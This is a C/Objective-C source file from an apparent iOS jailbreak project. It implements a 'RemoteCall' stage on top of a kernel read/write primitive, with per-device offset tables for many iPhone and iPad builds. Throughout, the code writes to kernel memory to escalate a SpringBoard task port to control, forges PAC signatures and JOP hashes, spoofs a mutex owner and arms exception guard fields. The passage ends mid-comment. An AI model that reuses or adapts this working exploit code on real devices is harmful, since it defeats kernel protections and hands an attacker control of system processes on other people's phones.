// Part of Terminus, https://github.com/Revealer-team/Terminus
// Copyright (C) 2026 Terminus contributors. License: GPL-3.0.
// Modified for Terminus since 2026-12-26. See PROVENANCE.txt and
// LICENSE-Terminus-GPL-3.0.txt in Terminus/terminus.

#import "duo_milestone.h"
#import "krw_private.h"
#import "rc_layout.h"
#import "../../../Kernel/terminus_backend.h"
#import "../../../TaskRop/Exception.h"

#import "offsets_24a94425.h"

#import <dlfcn.h>
#import <errno.h>
#import <mach/arm/thread_status.h>
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <mach/task_info.h>
#import <mach-o/dyld.h>
#import <mach-o/loader.h>
#import <objc/runtime.h>
#import <pthread.h>
#import <stdarg.h>
#import <stdatomic.h>
#import <signal.h>
#import <sys/proc.h>
#import <sys/sysctl.h>
#import <sys/ucontext.h>
#import <time.h>
#import <unistd.h>

/* Deprecated from the public SDK, but still exported by libSystem on the
 * exact target and used here only by the app-owned transition proof. */
extern int getcontext(ucontext_t *);

/* Present in libSystem on iOS, but intentionally omitted from the public SDK. */
extern kern_return_t mach_vm_allocate(vm_map_t, mach_vm_address_t *,
                                      mach_vm_size_t, int);
extern kern_return_t mach_vm_deallocate(vm_map_t, mach_vm_address_t,
                                        mach_vm_size_t);
extern kern_return_t mach_vm_write(vm_map_t, mach_vm_address_t, vm_offset_t,
                                   mach_msg_type_number_t);
extern kern_return_t mach_vm_read_overwrite(vm_map_t, mach_vm_address_t,
                                            mach_vm_size_t,
                                            mach_vm_address_t,
                                            mach_vm_size_t *);

/* libproc is present on iOS, but its public declarations are omitted from
 * the iPhoneOS SDK.  Keep the ABI-sized subset used to reject a retained
 * zombie PID before any post-delivery kernel write. */
enum {
    RCProcPIDTBSDInfo = 3,
    RCProcFlagInExit = 4,
};
typedef struct {
    uint32_t flags;
    uint32_t status;
    uint32_t xstatus;
    uint32_t pid;
    uint32_t ppid;
    uid_t uid;
    gid_t gid;
    uid_t ruid;
    gid_t rgid;
    uid_t svuid;
    gid_t svgid;
    uint32_t reserved;
    char command[16];
    char name[32];
    uint32_t nfiles;
    uint32_t pgid;
    uint32_t pjobc;
    uint32_t tdev;
    uint32_t tpgid;
    int32_t nice;
    uint64_t startSeconds;
    uint64_t startMicroseconds;
} RCDuoProcBSDInfo;
_Static_assert(sizeof(RCDuoProcBSDInfo) == 136,
               "unexpected proc_bsdinfo ABI");
extern int proc_pidinfo(int, int, uint64_t, void *, int);

static NSString *const KRWDuoRCErrorDomain = @"com.0xjohnny.krw.duo-rc";

static const uint64_t kDuoVAMask = 0x3ffffffffffULL;
static const uint64_t kDuoVASign = 0x20000000000ULL;
static const uint64_t kDuoTagMask = 0x0f00000000000000ULL;
static const uint64_t kDuoUserVAMask = 0x7fffffffffULL;

/* Runtime-resolved RemoteCall offset overrides, installed by the Duo
 * RemoteCall milestone when the exact-build table needs a probe. */
uint64_t TerminusResolvedAllproc;
uint64_t TerminusResolvedPidHashDescriptor;
uint64_t TerminusResolvedPlatformTaskPolicy;
uint32_t TerminusResolvedProcTaskOffset;
uint32_t TerminusResolvedThreadTROOffset;
uint32_t TerminusResolvedThreadROTaskOffset;
uint32_t TerminusResolvedTaskSharedSlideOffset;

static BOOL gRCDuoCleanupRequiresReboot;
static BOOL gRCDuoCleanupReopenSuffices;
static BOOL gRCDuoHelperQuarantined;
static pid_t gRCDuoCleanupRebootTargetPID;
static _Atomic pid_t gRCTargetPIDHint;
static _Thread_local BOOL gRCTargetPIDFromHint;

/* Keep helper-side transport drains below the kernel watchdog's ~91 second
 * no-checkin panic window so a stalled helper can return and quarantine. */
static const uint32_t kRCDuoHelperTransportTimeoutMs = 45000;
static pid_t RCTargetPIDFromArguments(void);
static BOOL RCTargetPIDWasHinted(void);
static int RCDuoProbePID(pid_t pid);

BOOL TerminusDuoCleanupRequiresReboot(void) {
    if (!gRCDuoCleanupRequiresReboot) return NO;
    // The retained handler lives on the old SpringBoard target thread. If
    // SpringBoard has restarted, that process/thread is gone; the latch should
    // not force a device reboot when a new SpringBoard can be targeted.
    // Ask the system, not the PID hint: that can still be the one from before a
    // respring while the session found the real SpringBoard by name.
    if (gRCDuoCleanupRebootTargetPID > 0 &&
        RCDuoProbePID(gRCDuoCleanupRebootTargetPID) == ESRCH) {
        gRCDuoCleanupRequiresReboot = NO;
        gRCDuoCleanupRebootTargetPID = 0;
        return NO;
    }
    return YES;
}

BOOL TerminusDuoCleanupReopenSuffices(void) {
    return gRCDuoCleanupReopenSuffices && TerminusDuoCleanupRequiresReboot();
}

/* iPhone16,2 / 24A446 keeps the older 0xfffffff... kernel layout whose VA
 * is 39 bits wide (the same layout the 24B156 legacy code documents).  The
 * 0xfffffe... A18/A19 targets use a 42-bit VA.  Canonicalizing with the
 * wrong width turns a ptrauth-signed pointer into a non-kernel value:
 * 0x43b4d965fc689380 -> 39-bit 0xffffffe5fc689380 (valid), 42-bit 0x165fc689380. */
static BOOL RCIsOldKernelVALayout(void) {
    KRWDuoRemoteCallTarget target = KRWDuoRemoteCallCurrentTarget();
    /* FULL-MATRIX-VA39 begin */
    if (target == KRWDuoRemoteCallTarget24A435iPad13_1 || target == KRWDuoRemoteCallTarget24A435iPad13_18 || target == KRWDuoRemoteCallTarget24A435iPad14_1 || target == KRWDuoRemoteCallTarget24A435iPad15_3 || target == KRWDuoRemoteCallTarget24A435iPad15_7
        || target == KRWDuoRemoteCallTarget24A435iPad15_8 || target == KRWDuoRemoteCallTarget24A435iPad16_1 || target == KRWDuoRemoteCallTarget24B115A13iPhone12_1 || target == KRWDuoRemoteCallTarget24B115A13iPhone12_3 || target == KRWDuoRemoteCallTarget24B115A13iPhone12_8
        || target == KRWDuoRemoteCallTarget24B115iPad12_1 || target == KRWDuoRemoteCallTarget24B115iPad13_1 || target == KRWDuoRemoteCallTarget24B115iPad13_18 || target == KRWDuoRemoteCallTarget24B115iPad14_1 || target == KRWDuoRemoteCallTarget24B115iPad15_3
        || target == KRWDuoRemoteCallTarget24B115iPad15_7 || target == KRWDuoRemoteCallTarget24B115iPad15_8 || target == KRWDuoRemoteCallTarget24B115iPad16_1 || target == KRWDuoRemoteCallTarget24B115iPhone13_1 || target == KRWDuoRemoteCallTarget24B115iPhone14_2
        || target == KRWDuoRemoteCallTarget24B115iPhone14_6 || target == KRWDuoRemoteCallTarget24B115iPhone14_7 || target == KRWDuoRemoteCallTarget24B115iPhone15_2 || target == KRWDuoRemoteCallTarget24B115iPhone15_4 || target == KRWDuoRemoteCallTarget24B115iPhone17_3
        || target == KRWDuoRemoteCallTarget24B115iPhone17_5) return YES;
    /* FULL-MATRIX-VA39 end */
    /* FINAL-GAPS-VA39 begin */
    if (target == KRWDuoRemoteCallTarget24A435iPad12_1 || target == KRWDuoRemoteCallTarget24A435iPad8_9 || target == KRWDuoRemoteCallTarget24B115iPad8_9) return YES;
    /* FINAL-GAPS-VA39 end */
    /* iPhone17,5 from Terminus PR #13, iPhone14,2 from PR #22: both are
     * 39-bit 0xfffffff... kernels like iPhone16,2. */
    return target == KRWDuoRemoteCallTarget24A446H18Phone16 ||
        target == KRWDuoRemoteCallTarget24A446H17Phone17_5 ||
        target == KRWDuoRemoteCallTarget24A446H17Phone17_1 ||
        target == KRWDuoRemoteCallTarget24A446H18Phone14 ||
        target == KRWDuoRemoteCallTarget24A446H13Phone13_3 ||
        target == KRWDuoRemoteCallTarget24A446Phone15 ||
        target == KRWDuoRemoteCallTarget24A446Phone14Pro ||
        target == KRWDuoRemoteCallTarget24B156A17 ||
        target == KRWDuoRemoteCallTarget24B5089gA18Pro ||
        target == KRWDuoRemoteCallTarget24B156A13;
}
// Upstream derives the VA width from the live kernel base. Prefer that
// resolved answer; the static target check above remains a fallback for probes
// that run before the dynamic layout has been resolved.
static uint32_t RCResolvedVABits(void) {
    const RCDemoLayout *layout = RCDemoCurrentLayout();
    if (layout && (layout->kernel_va_bits == 39 ||
                   layout->kernel_va_bits == 42)) {
        return layout->kernel_va_bits;
    }
    return RCIsOldKernelVALayout() ? 39 : 42;
}
static uint64_t RCVAMask(void) {
    return RCResolvedVABits() == 39 ? 0x7fffffffffULL : kDuoVAMask;
}
static uint64_t RCVASign(void) {
    return RCResolvedVABits() == 39 ? 0x4000000000ULL : kDuoVASign;
}

enum {
    RCASTGuard = 0x1000,
    RCOSReasonGuard = 23,
    RCThreadInMachException = 0x8000,
    RCThreadIdleOption = 0x80,
    RCArmMachineThreadDisableUserJOP = 0x1,
    RCArmThreadState64NoPtrauth = 0x1,
    RCArmThreadState64IBSignedLR = 0x2,
    RCArmThreadState64KernelSignedPC = 0x4,
    RCArmThreadState64KernelSignedLR = 0x8,
};

/*
 * A13 / 24B156 SpringBoard's second thread reads thread_options=0x2 while it
 * is idle at the initial target snapshot, then 0x6d2c once it is parked at the
 * general-session 0x401 return trap.  The H18 target restores 0x1000002 (and
 * the pre-arming snapshot is also 0x1000002), so the existing H18-style 0x2
 * restore was a lowering write on the A13 H12 carrier.  The write failed and
 * left the target in its exception path.  Use the A13 normal word observed at
 * the parked session (the 17 Pro Max H18 value remains untouched).
 */
static const uint64_t kRCDuoA13TargetOptionsNormal = 0x6d2c;

/* Exact 24A94425 stack layout for Terminus's blocked TRO helper. */
static const uint64_t kDuoTROStackSlotFromKernelSP = 0x128;
static const uint64_t kDuoTROMaskFromKernelSP = 0x138;

typedef struct {
    uint64_t x[29];
    uint64_t fp;
    uint64_t lr;
    uint64_t sp;
    uint64_t pc;
    uint32_t cpsr;
    uint32_t flags;
} RCDuoThreadState;

typedef struct {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t exception;
    uint32_t codeCount;
    uint64_t code[2];
    uint32_t flavor;
    uint32_t oldStateCount;
    RCDuoThreadState state;
    uint64_t padding[2];
} RCDuoExceptionMessage;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t retCode;
    uint32_t flavor;
    uint32_t newStateCount;
    RCDuoThreadState state;
} RCDuoExceptionReply;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    mach_msg_body_t body;
    mach_msg_port_descriptor_t thread;
    mach_msg_port_descriptor_t task;
    uint64_t ndr;
    uint32_t exception;
    uint32_t codeCount;
    uint64_t code[2];
    uint64_t padding[2];
} RCDuoDefaultExceptionMessage;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    uint64_t ndr;
    uint32_t retCode;
} RCDuoDefaultExceptionReply;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    mach_msg_body_t body;
    mach_msg_port_descriptor_t port;
    uint64_t cookie;
} RCDuoKmsgPortProbeMessage;

/* Internal ARM_SAVED_STATE64 layout consumed by machine_thread_set_state.
 * Keep its authenticated header qword and trailing word intact; only the
 * public register fields are translated into this snapshot. */
typedef struct {
    uint32_t flavor;
    uint32_t reserved;
    uint64_t x[29];
    uint64_t fp;
    uint64_t lr;
    uint64_t sp;
    uint64_t pc;
    uint32_t cpsr;
    uint32_t trailing;
    uint64_t far;
    uint64_t esr;
    uint64_t jophash;
} RCDuoSavedState64;

typedef struct {
    uint32_t flavor;
    uint32_t reserved;
    uint64_t x0;
} RCDuoSavedStateHead;

typedef struct {
    uint64_t x28;
    uint64_t fp;
    uint64_t lr;
    uint64_t sp;
    uint64_t pc;
    uint32_t cpsr;
    uint32_t trailing;
} RCDuoSavedStateTail;

_Static_assert(sizeof(RCDuoThreadState) == 0x110,
               "unexpected ARM_THREAD_STATE64 layout");
_Static_assert(sizeof(RCDuoExceptionMessage) == 0x160,
               "unexpected exception message layout");
_Static_assert(sizeof(RCDuoExceptionReply) == 0x13c,
               "unexpected exception reply layout");
_Static_assert(offsetof(RCDuoDefaultExceptionMessage, code) == 0x44,
               "unexpected mach_exception_raise request layout");
_Static_assert(sizeof(RCDuoDefaultExceptionMessage) == 0x64,
               "unexpected mach_exception_raise request size");
_Static_assert(sizeof(RCDuoDefaultExceptionReply) == 0x24,
               "unexpected mach_exception_raise reply size");
_Static_assert(offsetof(RCDuoSavedState64, x) == 0x8 &&
               offsetof(RCDuoSavedState64, lr) == 0xf8 &&
               offsetof(RCDuoSavedState64, pc) == 0x108 &&
               offsetof(RCDuoSavedState64, cpsr) == 0x110 &&
               offsetof(RCDuoSavedState64, jophash) == 0x128 &&
               sizeof(RCDuoSavedState64) == 0x130,
               "unexpected ARM_SAVED_STATE64 layout");
_Static_assert(sizeof(RCDuoSavedStateHead) == 0x10 &&
               sizeof(RCDuoSavedStateTail) == 0x30,
               "unexpected sparse ARM_SAVED_STATE64 layout");

static _Atomic int gRCDuoHelperExited;
static _Atomic int gRCDuoSetcontextProbeStage;
static ucontext_t gRCDuoSetcontextProbeContext;
static _Atomic int gRCDuoHelperResult;
static RCDuoWorkerIO *gRCDuoWorkerIO;
static BOOL gRCDuoWorkerIOQuarantined;
enum { RCDuoRetainedExceptionPortCapacity = 2 };
static mach_port_t
    gRCDuoRetainedExceptionPorts[RCDuoRetainedExceptionPortCapacity];

static void RCLog(krw_log_block_t logger, NSString *format, ...);
static NSError *RCError(NSInteger code, NSString *message);
static uint64_t RCLocalXPACD(uint64_t value);
static uint64_t RCLocalPACDA(uint64_t value, uint64_t modifier);
static BOOL RCUpgradeTaskPortToControl(
    uint64_t selfTask, uint64_t targetTask, mach_port_t targetName,
    uint64_t *wordAddressOut, uint64_t *originalWordOut,
    BOOL *mutatedOut, krw_log_block_t logger, NSError **error);
static BOOL RCValidateSpringBoardTaskPort(
    mach_port_t taskPort, pid_t expectedPID, BOOL requireRemoteMemory,
    krw_log_block_t logger, NSError **error);

static BOOL RCHasRetainedExceptionPortCapacity(void) {
    for (size_t index = 0;
         index < RCDuoRetainedExceptionPortCapacity; ++index) {
        if (!MACH_PORT_VALID(gRCDuoRetainedExceptionPorts[index]))
            return YES;
    }
    return NO;
}

static BOOL RCRetainExceptionPort(mach_port_t port) {
    if (!MACH_PORT_VALID(port)) return NO;
    for (size_t index = 0;
         index < RCDuoRetainedExceptionPortCapacity; ++index) {
        if (!MACH_PORT_VALID(gRCDuoRetainedExceptionPorts[index])) {
            gRCDuoRetainedExceptionPorts[index] = port;
            return YES;
        }
    }
    return NO;
}

/*
 * The forged mutex owner must also be the thread that performs the real
 * lock/unlock wake.  On 24A94425 lck_mtx_lock_slow only carries the waiter
 * bit into the acquired lock when the current thread matches the turnstile
 * inheritor.  A different caller can therefore clear an ownerless lock
 * without waking the parked TRO helper.
 *
 * Keep this thread entirely in userspace between publishing its port and the
 * controller's wake command.  In particular, the controller thread remains
 * free to block receiving the autonomous worker result without creating the
 * run-64 turnstile cycle.
 */
typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
    _Atomic int result;
    mach_port_t dummyThread;
    mach_port_t exceptionPort;
} RCDuoMutexWakeContext;

enum {
    RCDuoMutexWakeStarting = 0,
    RCDuoMutexWakeReady = 1,
    RCDuoMutexWakeRun = 2,
    RCDuoMutexWakeDone = 3,
    RCDuoMutexWakeCancel = 4,
    RCDuoMutexWakeCancelled = 5,
};

typedef struct {
    uint64_t savedState;
    uint64_t pc;
    uint64_t cpsr;
    uint64_t lr;
    uint64_t x16;
    uint64_t x17;
} RCDuoJOPHashInputs;

typedef struct {
    _Atomic int phase;
    _Atomic uint32_t threadPort;
    _Atomic uint64_t first;
    _Atomic uint64_t firstModifier;
    _Atomic uint64_t second;
    _Atomic uint64_t secondModifier;
    _Atomic uint64_t signedFirst;
    _Atomic uint64_t signedSecond;
    BOOL computeJOPHashes;
    RCDuoJOPHashInputs originalHashInputs;
    RCDuoJOPHashInputs redirectedHashInputs;
    uint64_t originalJOPHash;
    uint64_t redirectedJOPHash;
} RCDuoCoopPACContext;

typedef struct {
    mach_port_t thread;
    mach_port_t exceptionPort;
    void *stack;
    RCDuoCoopPACContext *cooperative;
    uint64_t kernelThread;
    uint64_t originalOptions;
    volatile uint64_t signedValues[2];
    BOOL expectDifferent;
    BOOL cooperativeCreated;
    BOOL optionsMarked;
    BOOL resumed;
    uint32_t localSharedCacheSlide;
    uint32_t targetSharedCacheSlide;
} RCDuoPACSigner;

static void RCInitializePACSigner(RCDuoPACSigner *signer);
static void RCDestroyPACSigner(RCDuoPACSigner *signer);
static BOOL RCPreparePACSigner(uint64_t selfTask,
                               uint64_t ropKey, uint64_t jopKey,
                               RCDuoPACSigner *signer, NSError **error);
static BOOL RCExecutePACSigner(RCDuoPACSigner *signer,
                               uint64_t first, uint64_t firstModifier,
                               uint64_t second, uint64_t secondModifier,
                               uint64_t *signedFirst,
                               uint64_t *signedSecond,
                               NSError **error);
static BOOL RCComputePACAndJOPHashes(
    RCDuoPACSigner *signer,
    uint64_t first, uint64_t firstModifier,
    uint64_t second, uint64_t secondModifier,
    const RCDuoJOPHashInputs *originalHashInputs,
    const RCDuoJOPHashInputs *redirectedHashInputs,
    uint64_t *signedFirst, uint64_t *signedSecond,
    uint64_t *originalJOPHash, uint64_t *redirectedJOPHash,
    NSError **error);

static void RCDuoHelperExitTrampoline(void *rawResult) {
    atomic_store_explicit(&gRCDuoHelperResult, (int)(uintptr_t)rawResult,
                          memory_order_relaxed);
    atomic_store_explicit(&gRCDuoHelperExited, 1, memory_order_release);
    pthread_exit(rawResult);
}

static void *RCDuoMutexWakeThread(void *rawContext) {
    RCDuoMutexWakeContext *context = rawContext;
    atomic_store_explicit(&context->threadPort, mach_thread_self(),
                          memory_order_relaxed);
    int starting = RCDuoMutexWakeStarting;
    if (!atomic_compare_exchange_strong_explicit(
            &context->phase, &starting, RCDuoMutexWakeReady,
            memory_order_release, memory_order_acquire)) {
        atomic_store_explicit(&context->result, KERN_ABORTED,
                              memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeCancelled,
                              memory_order_release);
        return NULL;
    }
    int phase = RCDuoMutexWakeReady;
    while (phase == RCDuoMutexWakeReady) {
        __asm__ volatile("yield");
        phase = atomic_load_explicit(&context->phase, memory_order_acquire);
    }
    if (phase == RCDuoMutexWakeRun) {
        kern_return_t kr = thread_set_exception_ports(
            context->dummyThread, 0, context->exceptionPort,
            EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
        atomic_store_explicit(&context->result, kr, memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeDone,
                              memory_order_release);
    } else {
        atomic_store_explicit(&context->result, KERN_ABORTED,
                              memory_order_relaxed);
        atomic_store_explicit(&context->phase, RCDuoMutexWakeCancelled,
                              memory_order_release);
    }
    return NULL;
}

static BOOL RCDuoIssueMutexWake(RCDuoMutexWakeContext *context,
                                BOOL *wakeThreadReleased,
                                krw_log_block_t logger, NSError **error) {
    if (!context ||
        atomic_load_explicit(&context->phase, memory_order_acquire) !=
            RCDuoMutexWakeReady) {
        if (error && !*error)
            *error = RCError(54, @"dedicated mutex wake thread was not ready");
        return NO;
    }
    RCLog(logger, @"RC DUO IO phase=mutex-wake state=begin owner=dedicated-thread");
    atomic_store_explicit(&context->phase, RCDuoMutexWakeRun,
                          memory_order_release);
    for (unsigned tick = 0; tick < 500; ++tick) {
        if (atomic_load_explicit(&context->phase, memory_order_acquire) ==
            RCDuoMutexWakeDone) break;
        usleep(10000);
    }
    int phase = atomic_load_explicit(&context->phase, memory_order_acquire);
    int kr = atomic_load_explicit(&context->result, memory_order_relaxed);
    BOOL released = phase == RCDuoMutexWakeDone;
    if (wakeThreadReleased) *wakeThreadReleased = released;
    RCLog(logger,
        @"RC DUO IO phase=mutex-wake state=done result=0x%x released=%d",
        kr, released);
    if (!released || kr != KERN_SUCCESS) {
        if (error && !*error) *error = RCError(54, [NSString stringWithFormat:
            @"dedicated dummy mutex wake failed: released=%d result=0x%x",
            released, kr]);
        return NO;
    }
    return YES;
}

BOOL krw_duo_remotecall_milestone_is_supported(void) {
    return KRWDuoRemoteCallOffsetsForCurrentTarget() != NULL;
}

BOOL krw_duo_general_pump_supported(void) {
    if (!krw_duo_remotecall_milestone_is_supported()) return NO;
    if (KRWDuoRemoteCallCurrentTarget() ==
        KRWDuoRemoteCallTarget24A446H18Phone14) return NO;
    return dlsym(RTLD_DEFAULT, "CFRunLoopRunInMode") != NULL &&
           dlsym(RTLD_DEFAULT, "ldexp") != NULL &&
           dlsym(RTLD_DEFAULT, "kCFRunLoopDefaultMode") != NULL;
}

static void RCLog(krw_log_block_t logger, NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *line = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    fprintf(stderr, "%s\n", line.UTF8String ?: "RC DUO log encoding failed");
    if (logger) logger(line);
}

static NSError *RCError(NSInteger code, NSString *message) {
    return [NSError errorWithDomain:KRWDuoRCErrorDomain code:code
                            userInfo:@{NSLocalizedDescriptionKey: message}];
}

static BOOL RCReadPortEntry(uint64_t task, mach_port_t name,
                            uint64_t *entryOut, uint64_t *rawPortOut,
                            NSError **error);

BOOL krw_duo_attach_worker_io(RCDuoWorkerIO *io, NSError **error) {
    if (!io || io->fd < 0 || !krw_is_ready() ||
        !krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(69, @"worker I/O is not connected");
        return NO;
    }
    KRWInfo info = krw_info();
    if (io->slide != info.kernelSlide || io->base != info.kernelBase ||
        gRCDuoWorkerIO != NULL) {
        if (error) *error = RCError(70,
            @"worker I/O boot identity mismatched or already attached");
        return NO;
    }
    gRCDuoWorkerIO = io;
    return YES;
}

void krw_duo_detach_worker_io(void) {
    gRCDuoWorkerIO = NULL;
}

BOOL krw_duo_worker_io_quarantined(void) {
    return gRCDuoWorkerIOQuarantined;
}

static BOOL RCRead(uint64_t address, void *value, size_t size,
                   NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIORead(gRCDuoWorkerIO, address, value, size,
                              &workerError)) return YES;
        if (error) *error = RCError(71, [NSString stringWithFormat:
            @"%@ worker read at 0x%016llx failed: %@", label, address,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kreadbuf(address, value, size);
    if (status == KRWStatusOK) return YES;
    if (error) {
        *error = RCError(status, [NSString stringWithFormat:
            @"%@ read at 0x%016llx failed: %@", label, address,
            krw_last_error().length ? krw_last_error() : @"unknown error"]);
    }
    return NO;
}

static BOOL RCRead64(uint64_t address, uint64_t *value,
                     NSError **error, NSString *label) {
    return RCRead(address, value, sizeof(*value), error, label);
}

static BOOL RCRead32(uint64_t address, uint32_t *value,
                     NSError **error, NSString *label) {
    return RCRead(address, value, sizeof(*value), error, label);
}

static BOOL RCReadSessionBegin(NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOReadSessionBegin(gRCDuoWorkerIO,
                                          &workerError)) return YES;
        if (error) *error = RCError(71, [NSString stringWithFormat:
            @"%@ worker read-session begin failed: %@", label,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kread_bulk_session_begin();
    if (status == KRWStatusOK) return YES;
    if (error) *error = RCError(status, [NSString stringWithFormat:
        @"%@ read-session begin failed: %@", label,
        krw_last_error().length ? krw_last_error() : @"unknown error"]);
    return NO;
}

static BOOL RCReadSessionEnd(NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOReadSessionEnd(gRCDuoWorkerIO,
                                        &workerError)) return YES;
        if (error) *error = RCError(71, [NSString stringWithFormat:
            @"%@ worker read-session end failed: %@", label,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_kread_bulk_session_end();
    if (status == KRWStatusOK) return YES;
    if (error) *error = RCError(status, [NSString stringWithFormat:
        @"%@ read-session end failed: %@", label,
        krw_last_error().length ? krw_last_error() : @"unknown error"]);
    return NO;
}

static BOOL RCWrite64(uint64_t address, uint64_t value,
                      NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOWrite64(gRCDuoWorkerIO, address, value,
                                 &workerError)) return YES;
        if (error) *error = RCError(72, [NSString stringWithFormat:
            @"%@ worker write at 0x%016llx failed: %@", label, address,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status;
    if (krw_uses_socket_carrier()) {
        status = krw_kwrite64_exact(address, value);
    } else {
        status = krw_kwrite64_observed(address, value);
        if (status == KRWStatusNotReady)
            status = krw_kwrite64_exact(address, value);
    }
    if (status == KRWStatusOK) return YES;
    if (error) {
        *error = RCError(status, [NSString stringWithFormat:
            @"%@ write at 0x%016llx failed: %@", label, address,
            krw_last_error().length ? krw_last_error() : @"unknown error"]);
    }
    return NO;
}

static BOOL RCWriteMonotonicMax64(uint64_t address, uint64_t value,
                                  NSError **error, NSString *label) {
    if (gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0) {
        NSError *workerError = nil;
        if (RCDuoWorkerIOMax64(gRCDuoWorkerIO, address, value,
                               &workerError)) return YES;
        if (error) *error = RCError(73, [NSString stringWithFormat:
            @"%@ worker max write at 0x%016llx failed: %@", label, address,
            workerError.localizedDescription ?: @"unknown"]);
        return NO;
    }
    int status = krw_uses_socket_carrier() ?
        krw_kwrite64_exact(address, value) :
        krw_kmax64(address, value);
    if (status == KRWStatusOK) return YES;
    if (error) {
        *error = RCError(status, [NSString stringWithFormat:
            @"%@ write at 0x%016llx failed: %@", label, address,
            krw_last_error().length ? krw_last_error() : @"unknown error"]);
    }
    return NO;
}

/*
 * Guard-field arming for repeated RemoteCall sessions.
 * Derived from runtime-validated fork commit 75068024c9 (issues #28, #317).
 *
 * RCWriteMonotonicMax64 lowers to an exact store (krw_kwrite64_exact, both
 * directly and through the worker's Max64 op) whenever the socket carrier is
 * active; only the older max-store carriers depend on the destination qword
 * not already exceeding the value being written. A prior session or a real
 * SpringBoard guard can leave mach_exc_info populated (os_reason/type/code),
 * making the H18 monotonic precondition fail on the next run even though an
 * exact overwrite is safe.
 *
 * XNU's mach_exception_ast() bzeroes mach_exc_info when it consumes
 * AST_MACH_EXCEPTION, and thread_ast_mach_exception() refuses to queue a new
 * guard while mach_exc_info.code is nonzero. On the exact carriers restore
 * the kernel-quiescent zero value instead of a stale nonzero snapshot so a
 * later guard can still be delivered. The max-store carriers keep the old
 * fail-closed monotonic contract and exact restore.
 */
static BOOL RCGuardPrepareSnapshot(BOOL exactWrites,
                                   uint64_t originalMachInfo,
                                   uint64_t originalCode,
                                   uint64_t machInfo,
                                   uint64_t guardCode,
                                   uint64_t *restoreMachInfo,
                                   uint64_t *restoreCode,
                                   BOOL *monotonicOut) {
    BOOL monotonic = machInfo > originalMachInfo && guardCode > originalCode;
    if (monotonicOut) *monotonicOut = monotonic;
    if (!monotonic && !exactWrites) return NO;
    if (restoreMachInfo) *restoreMachInfo = exactWrites ? 0 : originalMachInfo;
    if (restoreCode) *restoreCode = exactWrites ? 0 : originalCode;
    return YES;
}

static BOOL RCQuiesceTransport(uint32_t timeoutMs, krw_log_block_t logger,
                              NSError **error, NSString *phase) {
    RCLog(logger,
          @"RC DUO IO phase=transport-quiesce state=begin label=%@ timeout_ms=%u",
          phase, timeoutMs);
    NSError *workerError = nil;
    int status = gRCDuoWorkerIO && gRCDuoWorkerIO->fd >= 0 ?
        (RCDuoWorkerIOQuiesce(gRCDuoWorkerIO, &workerError) ?
            KRWStatusOK : KRWStatusPrimitiveFailed) :
        krw_transport_quiesce(timeoutMs);
    if (status != KRWStatusOK) {
        if (error) {
            *error = RCError(status, [NSString stringWithFormat:
                @"transport quiesce %@ failed: %@", phase,
                workerError.localizedDescription ?:
                    (krw_last_error().length ? krw_last_error() :
                        @"unknown error")]);
        }
        RCLog(logger,
              @"RC DUO IO phase=transport-quiesce state=failed label=%@ error=%@",
              phase, krw_last_error().length ? krw_last_error() : @"unknown");
        return NO;
    }
    RCLog(logger,
          @"RC DUO IO phase=transport-quiesce state=done label=%@",
          phase);
    return YES;
}

static uint64_t RCCanonicalize(uint64_t value) {
    uint64_t mask = RCVAMask();
    value &= mask;
    if (value & RCVASign()) value |= ~mask;
    return value;
}

static BOOL RCIsKernelPointer(uint64_t value) {
    uint64_t normalized = value | kDuoTagMask;
    return value != 0 &&
        (normalized & 0xfffffc0000000000ULL) == 0xfffffc0000000000ULL &&
        (value & RCVASign()) != 0;
}

/* iPhone18,x / iPhone19,x and iPad17,x+ tag kernel heap memory (MTE).
 * The iPad Air 5 M1 is 42-bit but not MTE; its proven RemoteCall path keeps
 * the non-MTE pointer policy and must not restore the four-bit heap tag. */
extern bool gKernelUsesMTE;
static BOOL RCKernelUsesMTE(void) {
    /* Match device_has_mte() (gKernelUsesMTE): every M1 iPad is 42-bit and
     * non-MTE, not just the shared Air 5 M1 target. */
    if (!gKernelUsesMTE) return NO;
    return RCResolvedVABits() == 42;
}

/* On MTE kernels a heap pointer keeps its logical tag in bits 59:56. Raw
 * pointers read from kernel fields can also carry PAC/sign bits in bits
 * 63:60, so do not require the top nibble to be 0xf. RCCanonicalize sets the
 * whole top byte to 0xff, which drops the tag; put the raw tag nibble back
 * after canonicalizing. Do not run XPACI on an already tagged wide-VA pointer. */
static uint64_t RCRestoreMTETag(uint64_t raw, uint64_t canonical) {
    if (!canonical || !RCKernelUsesMTE()) {
        return canonical;
    }
    return (canonical & ~kDuoTagMask) | (raw & kDuoTagMask);
}

static uint64_t RCPointerForAccess(uint64_t raw) {
    if (!raw) return 0;
    /* Always strip the ptrauth bits before the value is used as an
     * address.  The old tag-tolerant RCIsKernelPointer let signed pointers
     * such as 0xf0fffe019eff4580 through unchanged, and the following krw
